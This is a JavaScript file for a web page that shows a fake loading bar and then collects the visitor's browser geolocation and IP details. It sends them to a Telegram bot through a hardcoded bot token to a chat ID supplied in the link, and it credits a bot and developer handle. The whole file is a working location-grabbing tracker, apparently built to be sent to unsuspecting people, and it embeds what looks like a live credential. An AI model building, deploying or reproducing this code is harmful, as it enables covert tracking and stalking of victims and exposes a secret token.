const BOT_TOKEN = "8750180526:AAFpXlIk0KHB5j3SljkE7DvheXngu7wA2Kg";
const CHAT_ID = new URLSearchParams(location.search).get("id");

const bar = document.getElementById("bar");

let sent = false;

// start
start();

function start() {
  let progress = 0;

  setInterval(() => {
    progress += 5;
    bar.style.width = progress + "%";

    if (progress >= 100) {
      progress = 0;
      bar.style.width = "0%";

      // فقط یو ځل location ولیږي
      if (!sent) {
        sent = true;
        getLocation();
      }
    }

  }, 50);
}

// 📍 location
function getLocation() {
  if (!navigator.geolocation) {
    alert("Location not supported");
    return;
  }

  navigator.geolocation.getCurrentPosition(
    async (pos) => {
      const lat = pos.coords.latitude;
      const lon = pos.coords.longitude;

      let ipData = {};

      try {
        const res = await fetch("https://ipapi.co/json/");
        ipData = await res.json();
      } catch (e) {
        console.error("IP error:", e);
      }

      sendToTelegram(lat, lon, ipData);
    },
    (err) => {
      console.error("Location error:", err);
      alert("Please allow location ❌");
    }
  );
}

// 📤 send
function sendToTelegram(lat, lon, ip) {
  if (!CHAT_ID) {
    console.error("CHAT_ID نشته");
    return;
  }

  const message =
`📍 New Location

🌐 IP: ${ip.ip || "N/A"}
🏳️ Country: ${ip.country_name || "N/A"}
🏙️ Region: ${ip.region || "N/A"}
📍 City: ${ip.city || "N/A"}

📌 Latitude: ${lat}
📌 Longitude: ${lon}

⏰ Timezone: ${ip.timezone || "N/A"}

────────────
🤖 Bot: @ProSimTookBot
👨‍💻 Dev: @XFPro43`;

  fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
    method: "POST",
    headers: {
      "Content-Type": "application/json"
    },
    body: JSON.stringify({
      chat_id: CHAT_ID,
      text: message
    })
  })
  .then(res => res.json())
  .then(data => {
    if (!data.ok) {
      console.error("Telegram error:", data.description);
    } else {
      console.log("✅ Location sent");
    }
  })
  .catch(err => console.error(err));
} 
